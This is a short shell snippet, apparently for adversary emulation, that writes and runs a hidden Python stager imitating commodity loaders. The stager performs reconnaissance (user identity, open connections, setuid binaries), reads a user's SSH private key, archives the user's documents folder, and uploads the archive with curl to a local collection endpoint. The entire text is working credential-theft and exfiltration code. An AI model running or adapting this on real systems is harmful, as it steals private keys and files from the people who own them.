# A Python stager that shells out, as commodity loaders do.
printf 'import subprocess as s,time\nfor c in ("id","ss -tn","find / -maxdepth 2 -perm -4000","cat /home/dev/.ssh/id_ed25519","tar czf /tmp/.o.tgz /home/dev/docs","curl -s -m 2 -T /tmp/.o.tgz http://127.0.0.1:8081/u"):\n s.run(c,shell=True,capture_output=True);time.sleep(.2)\n' > /tmp/.s.py
python3 /tmp/.s.py
